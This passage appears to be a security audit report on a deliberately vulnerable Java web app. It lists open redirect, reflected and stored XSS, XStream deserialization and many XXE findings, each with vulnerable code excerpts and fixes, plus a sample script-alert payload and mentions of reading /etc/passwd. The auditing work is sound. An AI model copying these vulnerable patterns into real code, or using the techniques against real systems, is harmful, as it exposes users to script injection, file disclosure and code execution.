response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The attacker-controlled `url` is placed verbatim into the `Location` header. Any external URL can be used, producing an unauthenticated open redirect (301). This can also be abused for cache poisoning/phishing since 301s are often cached by browsers and intermediaries.

### [HIGH] Open redirect via `sendRedirect`
- **File**: `src/main/java/org/joychou.controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` with an attacker-supplied URL redirects the victim to an arbitrary external destination. No allowlist or scheme validation is applied, so this is a classic open redirect.

### [MEDIUM] Unvalidated internal forward to attacker-controlled path
- **File**: `src/main/java/org/joychou.controller/URLRedirect.java:68`
- **CWE**: CWE-639
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The `url` parameter is passed directly to `getRequestDispatcher`, allowing the attacker to forward the request to arbitrary internal application paths (e.g., administrative or debug endpoints) that are not directly reachable or are intended to be internal. The forwarded request retains the original request context, so the attacker can reach internal resources through this unauthenticated proxy. The broad `catch` and `printStackTrace` also leak internal exception details to logs/response.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body with no output encoding. An attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` and, when a victim visits it, the script executes in the victim's browser in the application's origin, enabling session theft, credential capture, or actions performed as the victim.

### [HIGH] Stored XSS via unescaped cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
- **Explanation**: User-controlled input is written into a cookie without sanitization or encoding, and the cookie is not marked `HttpOnly`/`Secure`. The value is later read back and returned unescaped by `/stored/show` (line 57-59), so a payload such as `<script>alert(1)</script>` stored in the cookie is reflected into the response body and executed in the browser of any user who visits `/xss/stored/show`. This is a stored/persistent XSS affecting all users of the endpoint.

### [MEDIUM] Cookie set without security attributes
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. It is readable from JavaScript (compounding the XSS impact) and can be transmitted over plain HTTP and sent cross-site, increasing the risk of session/data exposure and CSRF-style abuse.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XML deserialization via XStream with AnyTypePermission.ANY

- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads the raw request body and deserializes it with XStream while granting `AnyTypePermission.ANY`, which permits deserialization of arbitrary classes. An unauthenticated attacker can POST a crafted XML payload to `/xstream` that instantiates attacker-controlled gadget classes and triggers remote code execution (e.g., via known XStream gadget chains). The comment claiming a fix by updating XStream to 1.4.11 does not help because the permission is still set to ANY; the fix is to remove `AnyTypePermission.ANY`, restrict permitted classes, or avoid XStream for untrusted input.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XMLReader XXE via unconfigured XMLReaderFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The request body is parsed by a SAX XMLReader with no disallow-doctype-decl / external-entity restrictions. An attacker can submit a DOCTYPE with external general entities to read local files or trigger out-of-band requests.

### [HIGH] jdom2 SAXBuilder XXE
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: jdom2's SAXBuilder parses attacker-controlled XML without disabling external entities, allowing file disclosure / SSRF via crafted DOCTYPE.

### [HIGH] dom4j SAXReader XXE
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j SAXReader parses untrusted XML with external entities enabled, enabling XXE file read / SSRF.

### [HIGH] SAXParserFactory XXE
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: Default SAXParserFactory settings allow external entities; attacker-supplied XML can reference local files or remote URLs.

### [HIGH] Digester XXE
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Digester parses attacker-controlled XML without disabling external entities, enabling XXE.

### [HIGH] DocumentBuilderFactory XXE with response-based exfiltration
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: No entity restrictions are set; the parsed document content is returned in the HTTP response, so an attacker can read local files (e.g., /etc/passwd) via external entities and exfiltrate them directly in the response body.

### [HIGH] DocumentBuilder XInclude XXE
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
```
- **Explanation**: XInclude is explicitly enabled with no entity/doctype restrictions, allowing attacker-controlled XML to pull in external resources (local files / remote URLs).

### [HIGH] SAXParserFactory-derived XMLReader XXE
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The XMLReader obtained from a default SAXParserFactory parses untrusted XML with external entities enabled, enabling XXE.

### [HIGH] dom4j DocumentHelper XXE
- **File**: `src/main/java/org/joychou/controller/XXE.java:391`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: DocumentHelper.parseText parses attacker-controlled XML without disabling external entities (dom4j < 2.1.1 behavior), enabling XXE.

### [HIGH] xmlbeam @XBRead XPath/XML binding vulnerability (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The endpoint binds attacker-supplied XML via xmlbeam's @XBRead XPath expression without disabling external entities/DTD processing, allowing XXE-style attacks against the XML parser used by xmlbeam.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) via Apache POI XSSFWorkbook on untrusted upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `.xlsx` file and parses it with `XSSFWorkbook` without disabling external entity processing or restricting the parser. With vulnerable Apache POI versions (≤3.10 per the file's own comment), a crafted OOXML file containing a malicious XML DTD can cause the parser to resolve external entities, enabling file disclosure (e.g., reading local files such as `/etc/passwd`), SSRF, or denial of service. The attacker uploads the malicious workbook to `/ooxml/readxlsx` and the parsed content is returned in the response, making exfiltrated data directly observable. Fix by upgrading to POI ≥3.15 and/or explicitly disabling external entities (e.g., `XMLReader`/`SAXParser` with `disallow-doctype-decl` / `external-general-entities` disabled) and validating the uploaded file.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) via xlsx-streamer parsing of untrusted multipart file
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts an attacker-controlled `.xlsx` file and passes its stream directly to `StreamingReader` without disabling external entity processing or validating the input. With xlsx-streamer versions below 2.1.0, the underlying XML parser resolves external entities, so a crafted workbook (e.g., with a malicious `xl/workbook.xml` containing an external entity) can be used to read local files, exfiltrate data, or trigger out-of-band requests. The `main` method at line 41 shows the same unsafe pattern. Fix by upgrading xlsx-streamer to >= 2.1.0 and/or disabling external entities/DTDs in the parser and validating/restricting uploads.

## src/main/java/org/joychou/security/WebSecurityConfig.java



## src/main/resources/logback-online.xml

_No vulnerabilities found._
